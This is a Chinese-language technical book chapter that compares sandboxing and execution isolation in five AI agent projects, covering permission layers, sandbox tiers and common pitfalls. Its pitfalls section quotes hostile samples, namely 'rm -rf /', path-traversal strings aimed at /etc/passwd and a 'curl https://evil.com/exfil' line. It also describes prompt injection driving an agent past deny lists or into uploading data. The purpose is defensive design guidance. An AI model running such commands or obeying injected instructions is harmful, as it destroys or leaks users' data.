# 第 10 章　安全沙箱与执行隔离

> **本部分**：第三部分：交叉主题
> **来源**：综合对比（基于已写完的 5 个项目）
> **覆盖项目**：Claude Code v2.1.88 · OpenCode v1.2.27 · Pi Agent v0.83.0 · DeerFlow 2.0 · OpenClaw
> **阅读时间**：约 8 分钟
> **上一章**：[第 9 章　存储后端](/project/agent-system-patterns-main/09-storage)
> **下一章**：[第 11 章　错误恢复与重试策略](/project/agent-system-patterns-main/11-error-recovery)

> 权限系统管"逻辑上能不能做"，沙箱管"物理上能不能做"——前者是软门，后者是围墙

### 10.1　沙箱 vs 权限：两套不同的"安全"

回顾 04-permissions 章的三级动作（allow / deny / ask），那是**逻辑层**的判断：模型"看到的工具列表"和"执行前的人工审批"。沙箱则是**物理层**的隔离：即使工具被调用了，进程也只能动沙箱允许动的东西。

| 层次 | 答的是"什么" | 答的是"怎么" |
|------|--------------|--------------|
| 权限系统 | 模型能不能调用 | 通过 `deny` 隐藏工具 + `ask` 弹窗 |
| 沙箱 | 调用后能影响什么 | 通过文件系统 / 进程 / 网络隔离 |

**一个常见误解**：以为"deny 了就安全了"。但 deny 只是"模型看不到工具"——如果有 prompt injection 让模型绕过工具列表直接构造 shell 命令，deny 完全不起作用。沙箱才是最后一道防线。

### 10.2　5 项目横向对比

| 项目 | 沙箱形态 | 文件系统隔离 | 网络隔离 | 进程隔离 | 凭据隔离 |
|------|----------|--------------|----------|----------|----------|
| **Claude Code** | SandboxManager + bash AST 解析 | cwd 限制 + 路径白名单 | 隐式（无网络工具默认） | 单进程 | 7 级认证链 |
| **OpenCode** | bash sandbox + `external_directory` | 显式白名单 + `Truncate` 路径 | 隐式 | 单进程 | Provider 密钥 |
| **Pi Agent** | ExecutionEnv + 按路径隔离 | tool IO 委托 | 隐式 | 单进程 | OAuth token 短期 |
| **DeerFlow** | **最系统化**——多种实现 | workspace / uploads / outputs 三目录 | 容器级 | **容器级隔离** | Checkpointer 独立 |
| **OpenClaw** | `execHost` / `execSecurity` / `execAsk` 三参 | 跨 40+ 渠道各自配置 | 通道级 | Manager 调度 | 跨渠道独立 |

### 10.3　沙箱的三个层次

按隔离强度从弱到强：

**Layer 1：tool-level 沙箱（最弱）**
- 工具自己负责"只动允许动的东西"
- 例：Pi Agent 的 `withFileMutationQueue` 是在工具层做的并发互斥，间接也是安全机制
- 优点：零运行时开销；缺点：每个工具都要自己实现，容易漏

**Layer 2：process-level 沙箱**
- 整个 Agent 进程运行在受限环境中
- 例：Claude Code 的 `bashToolHasPermission` 解析命令后判断；OpenCode 的 `external_directory` 拦截跨目录访问
- 优点：所有工具自动受益；缺点：粒度粗，可能误伤

**Layer 3：container-level 沙箱（最强）**
- 整个执行环境跑在容器/Docker 里
- 例：DeerFlow 的 `SandboxState` 支持 `local` / `docker` / `e2b` 多种实现
- 优点：物理隔离，几乎不可能逃逸；缺点：性能开销大、需要基础设施

**5 个项目的层次选择**：
- **DeerFlow 走 Layer 3**：研究类任务需要重型隔离（用户可能跑任意代码）
- **Claude Code / OpenCode 走 Layer 2 + 部分 Layer 1**：CLI 工具默认信任 cwd，只对外部路径做严格管控
- **Pi Agent 走 Layer 1**：默认信任开发者的本地环境
- **OpenClaw 走 Layer 2 + 通道级隔离**：每个 IM 渠道单独配置

把 3 层沙箱画成层次图，物理边界和性能开销的取舍就清楚了：

```mermaid
flowchart TB
    L1["<b>Layer 1 · tool-level</b><br/>工具自己负责隔离<br/>例: Pi withFileMutationQueue"]
    L2["<b>Layer 2 · process-level</b><br/>整个 Agent 进程受限<br/>例: Claude Code / OpenCode"]
    L3["<b>Layer 3 · container-level</b><br/>容器 / 远程沙箱<br/>例: DeerFlow docker / e2b"]

    L1 -->|"<b>开销 0ms</b><br/>所有工具需自实现<br/>易漏"| L1D
    L2 -->|"<b>开销 5-20ms/次</b><br/>所有工具自动受益<br/>粒度粗"| L2D
    L3 -->|"<b>开销 200-2000ms/启动</b><br/>物理隔离<br/>需基础设施"| L3D

    L1D["代表项目:<br/>Pi Agent"]
    L2D["代表项目:<br/>Claude Code · OpenCode · OpenClaw"]
    L3D["代表项目:<br/>DeerFlow"]

    style L1 fill:#dcf2dc,stroke:#2d7a3a,color:#1a4a23
    style L2 fill:#fff3d6,stroke:#b88a1a,color:#5e4410
    style L3 fill:#fadcdc,stroke:#a83838,color:#5e1f1f
    style L1D fill:#dcf2dc,stroke:#2d7a3a,color:#1a4a23
    style L2D fill:#fff3d6,stroke:#b88a1a,color:#5e4410
    style L3D fill:#fadcdc,stroke:#a83838,color:#5e1f1f
```

**3 层对比表**：

| 层次 | 隔离强度 | 性能开销 | 代表项目 | 适用场景 |
|------|----------|----------|----------|----------|
| Layer 1 (tool) | 弱 | 0ms | Pi | 开发者本机 |
| Layer 2 (process) | 中 | 5-20ms/次 | Claude Code / OpenCode / OpenClaw | 共享服务器 |
| Layer 3 (container) | 强 | 200-2000ms/启动 | DeerFlow | 多租户 / 不隔离的环境 |

**为什么 DeerFlow 走 Layer 3**：

- 研究类任务需要装 Python 包、跑 Jupyter notebook、调 GPU
- 用户可能执行任意代码（notebook cell、shell 命令）
- 必须重型隔离——Layer 1/2 装不住任意代码

**为什么 Pi 走 Layer 1**：

- 信任开发者本机环境
- 性能敏感（每次 `bash` 都要等 1 秒 = 体验灾难）
- Pi 的"promise 链互斥"是 Layer 1 的优雅实现

### 10.4　DeerFlow 的沙箱抽象层（最系统化）

DeerFlow 的 `SandboxState` 把沙箱做成了可插拔抽象：

```python
class SandboxState(TypedDict):
    sandbox_id: str | None

# 4 种实现
- local:        本地进程，零开销
- docker:       容器隔离，中等开销
- e2b:          远程沙箱（e2b.dev），重型隔离
- (未来可加): gVisor / Firecracker / Wasm
```

**关键设计**：
- `sandbox` 是 `ThreadState` 的一个字段，由 `SandboxMiddleware` 管理生命周期
- Sub-agent 继承父 Agent 的 sandbox，但可以请求独立沙箱
- 沙箱状态变更通过 LangGraph 的 Reducer 合并到状态机
- 沙箱与 workspace（`ThreadDataState`）解耦——同一份数据可以跑在不同沙箱里

### 10.5　OpenCode 的 `external_directory` 设计

OpenCode 走的是"白名单 + 显式授权"路线：

```typescript
// opencode permission 系统
explore: {
  permission: Permission.fromConfig({
    "*": "deny",                // 先禁止一切
    grep: "allow",              // 再白名单只读工具
    external_directory: {
      "*": "ask",               // 跨目录操作一律 ask
      "~/projects/*": "allow",  // 白名单目录
      "{skill_dir}/*": "allow", // Skill 目录默认允许
    }
  })
}
```

**`external_directory` 模式的好处**：
- 即使工具有 bug 试图访问 `~/.ssh/`，也会被 `ask` 拦截
- Skill 目录自动白名单，避免每次都要确认
- 与"deny 即不可见"不同，deny 在这里只阻止"写入"，`ask` 提示"读需要确认"

### 10.6　Pi Agent 的 ExecutionEnv（最简洁）

Pi 没有专门的沙箱模块，但通过两个设计实现等效隔离：

1. **按路径的 promise 链互斥**（`withFileMutationQueue`）—— 防并发写冲突
2. **`getApiKey` 每次调用都解析**—— 防 OAuth token 过期用错

```typescript
// pi-agent-core
const withFileMutationQueue = (path) => {
  const canonical = canonicalPath(path)  // 规范化路径
  const prev = queues.get(canonical) ?? Promise.resolve()
  const next = prev.then(() => doWrite())
  queues.set(canonical, next)
  return next
}
```

这是"在正确层次解决并发"——既提速（不同文件并行）又安全（同文件串行）。`WeakMap` 以 `ExecutionEnv` 为键，环境回收时队列也自动清理。

### 10.7　共同的设计要点

1. **沙箱 vs 权限的边界**：deny 是逻辑层（模型看不到工具），sandbox 是物理层（即使调用了也只能动允许的东西）。两者必须同时存在才完整。
2. **路径规范化是基础设施**：所有沙箱（OpenCode / Pi / Claude Code）都用 `canonicalPath` 把 `./foo` 和 `/abs/foo` 合并——避免通过路径变体绕过白名单。
3. **白名单 > 黑名单**：5 个项目都倾向"先 deny 再白名单"，而非"先 allow 再黑名单"。新工具默认 deny，符合 fail-safe 默认。
4. **沙箱的失败模式**：误伤（合法操作被拦截）、绕过（沙箱漏掉某种攻击面）、性能开销（容器/系统调用）。设计时必须明确接受哪种。
5. **多渠道系统的隔离粒度**：OpenClaw 走"按渠道独立配置"路线——Discord 渠道沙箱可以比 CLI 渠道更严格，因为 Discord 用户更不可信。

### 10.8　5 个项目都没有的事

- **eBPF / seccomp / Landlock** 这类内核级沙箱——5 个项目都依赖用户态方案
- **Sealed Secrets**（运行时解密凭据）—— OpenClaw 的 7 级认证链是最近的尝试
- **WASM 沙箱**（如 Anthropic 在 Claude Code 用的）—— 闭源，没在 5 个开源项目里

### 10.9　实战陷阱：沙箱最常踩的 5 个坑

沙箱是"看起来是安全工程"——但 5 个项目里沙箱 bug 几乎都来自以下 5 个反直觉点：

1. **"deny 了就安全"的错觉**（04 章已经讲过，但沙箱视角下要再说一次）  
   04 章讲过：deny 只是"模型看不到工具"。  
   **沙箱视角**：即使 deny 了，**如果模型通过 prompt injection 诱导自己"想出一个新工具"**（比如直接拼 `bash` 命令 `rm -rf /`），deny 完全失效。  
   **对策**：沙箱必须**独立于权限**——把 `bash` 命令的"可执行文件"也限制在白名单（如 `/usr/bin/ls`、`/usr/bin/grep`），不是"工具白名单"。  
   5 个项目里只有 DeerFlow 走容器能彻底免疫；其他 4 个项目靠"路径白名单"+"bash AST 解析"做软隔离。

2. **路径白名单的规范化失败**  
   "白名单 `/tmp/safe`"看似简单，但以下变体都能绕过：  
   - `/tmp/safe/../etc/passwd` —— 路径遍历  
   - `/tmp/safe/.git/HEAD` —— 进入子目录  
   - `//tmp/safe/` —— 双斜杠  
   - `/tmp/safe/./` —— 当前目录  
   - macOS 的 `/private/tmp/safe`（symlink 到 `/tmp/safe`）  
   - 大小写差异（macOS 默认不敏感）  
   - NTFS 的 8.3 短名（`C:\PROGRA~1`）  
   
   **对策**（5 个项目都做但程度不同）：  
   - 必须用 `realpath()` / `path.resolve()` 解析 symlink  
   - 必须 `canonicalize`（去除 `.` / `..` / 双斜杠）  
   - Windows 上禁用 8.3 短名：`fsutil 8dot3name query`  
   - 跨平台时先 `path.normalize` 再 `path.resolve` 再检查前缀

3. **容器沙箱的"网络隔离"配置错误**  
   DeerFlow 的 docker / e2b 沙箱看似安全，但**网络默认是开的**——容器内能访问任何外部地址。  
   **坑**：模型能通过 `curl https://evil.com/exfil?data=...` 把用户的代码传出去。  
   **对策**：  
   - docker：必须 `--network none`（完全无网络）或 `--network isolated`（自定义网络）  
   - e2b：用 `blockNetwork()` API 显式禁用  
   - iptables / nftables：deny all + 显式 allow 必要域名  
   - **关键**：容器沙箱的"安全"是**网络 + 文件系统 + 进程**三层都关掉，缺一不可

4. **性能开销被低估**  
   - Layer 1（tool-level）：零开销  
   - Layer 2（process-level）：每次命令 fork + 检查，~5-20ms 开销  
   - Layer 3（container-level）：每次启动容器 200-2000ms（取决于镜像）  
   
   **坑**：用户跑 1000 次 `grep`，每次都启动新容器 = 2-30 分钟的纯启动开销。  
   **对策**：  
   - 容器沙箱必须**长连接池**——`SandboxPool` 保持 N 个 idle 沙箱，分配 + 回收  
   - Layer 2 的检查要**批量化**——不要每条命令都解析 AST  
   - DeerFlow 的 `SandboxState` 在 LangGraph 里复用——同一会话复用同一沙箱

5. **prompt injection 仍能绕过 sandbox**  
   沙箱**不能防御 prompt injection**——攻击者让模型"误以为"用户给了新指令，模型可能主动调用 `webfetch` 把数据上传。  
   **对策**：沙箱 + 权限 + 输出审计**必须联合**——只沙箱文件系统/进程/网络，权限 deny 危险工具（如 `webfetch`），输出审计用正则检测"看起来像凭据/代码"的字符串。  
   5 个项目里只有 OpenClaw 显式做了"输出字符串审计"——其他 4 个靠"deny 危险工具"做软防护。

### 10.10　源码定位：5 个项目的沙箱实现在哪里

| 项目 | 核心文件 | 关键类型 / 函数 |
|------|----------|-----------------|
| **Claude Code** | `src/utils/bash.ts` + `src/tools/BashTool.ts` + `src/services/sandbox.ts` | `parseBashCommand()` AST 解析 / `SandboxManager` / `bashToolHasPermission` |
| **OpenCode** | `packages/opencode/src/permission/external-directory.ts` + `tool/bash.ts` | `external_directory` 模式 / bash sandbox / `Truncate` 路径处理 |
| **Pi Agent** | `packages/pi-agent-core/src/utils/execution-env.ts` + `tools/file-mutation.ts` | `ExecutionEnv` / `withFileMutationQueue` / `canonicalPath` / `WeakMap` 队列 |
| **DeerFlow** | `src/sandbox/{local,docker,e2b}_sandbox.py` + `src/sandbox/base.py` + `src/sandbox/middleware.py` | `BaseSandbox` / `DockerSandbox` / `E2BSandbox` / `SandboxMiddleware` |
| **OpenClaw** | `packages/infra/src/security/exec.ts` + `packages/infra/src/security/policy.ts` | `runExec` 三参 (`execHost` / `execSecurity` / `execAsk`) / 通道级 policy |

**快速读法建议**：
- 想看"bash AST 解析" → 读 Claude Code 的 `utils/bash.ts` 的 `parseBashCommand()`，注意它处理 `&&` / `||` / `|` 链
- 想看"external_directory 模式" → 读 OpenCode 的 `permission/external-directory.ts`
- 想看"路径规范化" → 读 Pi 的 `utils/execution-env.ts` 的 `canonicalPath()`
- 想看"容器沙箱抽象" → 读 DeerFlow 的 `sandbox/base.py` 的 `BaseSandbox` 接口
- 想看"通道级沙箱策略" → 读 OpenClaw 的 `security/policy.ts`

### 10.11　决策记录：3 种沙箱层次的选型

第 1 章已经讨论过 Provider 路线——这里讨论**沙箱层次**的选型。

**Layer 1（tool-level）适合：**
- 开发者本机工具
- 信任用户的环境
- 性能敏感（每次调用都跑）
- 5 个项目：Pi 是最纯粹的 Layer 1

**Layer 2（process-level）适合：**
- CLI 工具（默认信任 cwd，限制外部路径）
- 共享服务器（多用户隔离）
- 5 个项目：Claude Code / OpenCode 走这条

**Layer 3（container-level）适合：**
- 研究类长任务（用户可能跑任意代码）
- 多租户服务（Docker Swarm / K8s）
- 不可信输入（如 web 抓取的内容喂给 Agent）
- 5 个项目：DeerFlow 走这条

**关键判断**：选沙箱层次时，问自己 4 个问题：

1. **Agent 跑在哪？**  
   开发者本机 → Layer 1 够用  
   服务器 → Layer 2  
   多租户 / 不隔离的环境 → Layer 3

2. **用户会跑"任意代码"吗？**  
   是（研究类 / 数据科学）→ Layer 3  
   否（编码 Agent，只动自己项目）→ Layer 2

3. **性能要求？**  
   严苛（毫秒级）→ Layer 1  
   一般（秒级）→ Layer 2  
   不敏感（分钟级）→ Layer 3

4. **运维成本能承担吗？**  
   容器需要 Docker / K8s / e2b 账户——不是所有项目都愿意承担

**为什么不都走 Layer 3**：容器的 200-2000ms 启动开销对编码 Agent 是"卡到不能用"——用户每次 `bash` 都要等 1 秒，**体验灾难**。Layer 3 只在"必须重型隔离"时用。

**DeerFlow 为什么是异类**：研究类任务往往需要"装 Python 包、跑 Jupyter notebook、调 GPU"——这些动作**没有 Layer 1/2 能安全承载**，必须 Layer 3。

---

**上一章**：[第 9 章　存储后端](/project/agent-system-patterns-main/09-storage)
**下一章**：[第 11 章　错误恢复与重试策略](/project/agent-system-patterns-main/11-error-recovery)
